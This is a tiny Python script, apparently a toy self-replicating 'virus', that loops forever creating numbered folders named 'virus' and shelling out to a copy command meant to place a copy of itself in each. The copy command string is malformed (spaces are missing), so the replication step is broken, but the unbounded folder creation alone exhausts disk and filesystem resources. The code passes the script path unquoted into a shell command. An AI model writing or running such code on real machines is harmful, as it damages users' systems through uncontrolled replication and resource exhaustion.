from sys import argv
import os

folder_name = "virus"
count = 0
script = argv
main_file_name = str(script[0])
while True:
    count += 1
    temp = folder_name+str(count)
    os.mkdir(temp)
    os.system(r"copy"+main_file_name +"{0}".format(temp))
